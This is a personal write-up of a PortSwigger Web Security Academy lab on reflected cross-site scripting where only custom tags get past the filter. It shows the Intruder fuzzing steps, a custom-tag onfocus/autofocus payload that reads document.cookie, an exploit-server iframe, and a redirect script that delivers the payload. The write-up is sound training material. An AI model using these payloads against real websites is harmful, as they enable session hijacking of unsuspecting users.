## Lab 15 : Reflected XSS into HTML context with all tags blocked except custom ones

Searched a text.

```http
GET /?search=hello HTTP/2
Host: 0aa1009504814aa380c703c500b10062.web-security-academy.net
Cookie: session=REDACTED
User-Agent: Mozilla/5.0 (X11; Linux x86_64; rv:140.0) Gecko/20100101 Firefox/140.0
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8
Accept-Language: en-US,en;q=0.5
Accept-Encoding: gzip, deflate, br
Upgrade-Insecure-Requests: 1
Sec-Fetch-Dest: document
Sec-Fetch-Mode: navigate
Sec-Fetch-Site: none
Sec-Fetch-User: ?1
Priority: u=0, i
Te: trailers
```

After sending `<script>` as input it showed `Tag not allowed` error this means HTML tag don't works here.

I sent same request to intruder changed the search to:
```
GET /?search=<§§> HTTP/2
```
Then copied the tags for attack from [XSS Cheat Sheet](https://portswigger.net/web-security/cross-site-scripting/cheat-sheet) . And pasted in payload configuration.

After the attack finished got some 200 responses.

<img width="1920" height="848" alt="tag-pic" src="https://github.com/user-attachments/assets/e1af7220-51d3-4142-9ce6-63c6dcc32723" />

From here I choose `xss` tag as it worked while testing a small payload in the site.

The payload is `<xss>test</xss>` and saw it actually reflected the `test`as result.
```http
https://0aa1009504814aa380c703c500b10062.web-security-academy.net/?search=%3Cxss%3Etest%3C/xss%3E
```

<img width="1920" height="842" alt="tag-test" src="https://github.com/user-attachments/assets/bb1f15f5-f31d-41e2-bc1d-079abb3bf1ca" />

In intruder sent this . And copied the events from xss cheat sheet and pasted in payload configuration.

```http
GET /?search=<xss%20§§=1> HTTP/2
```

Saw all event tags where coming with 200 responses. So I searched for solution in the lab and found `onfocus` tag can actually trigger automatically when sent to exploit server.

So our payload will be `<xss onfocus=alert(document.cookie) tabindex=1 autofocus>` . `tabindex` makes the `xss` focusable and `autofocus` launches the page automatically.

Now open `Go to exploit server` in the lab ,in `Body` part I used this code

```http
<iframe src="https://0aa1009504814aa380c703c500b10062.web-security-academy.net/?search=%3Cxss+onfocus%3Dalert(document.cookie)+tabindex%3D1+autofocus%3E"></iframe>
```

Then click `Store` and click `Deliver exploit to victim` . But saw the lab hasn't solved so I just copied the `src` link and pasted in the search browser of firefox, It showed the alert ,which means it worked but the lab isn't accepting this payload.

So to solve the lab I need to give the portswigger's payload.

```http
<script> location = 'https://YOUR-LAB-ID.web-security-academy.net/?search=%3Cxss+id%3Dx+onfocus%3Dalert%28document.cookie%29%20tabindex=1%3E#x'; </script>
```
After this lab was solved.
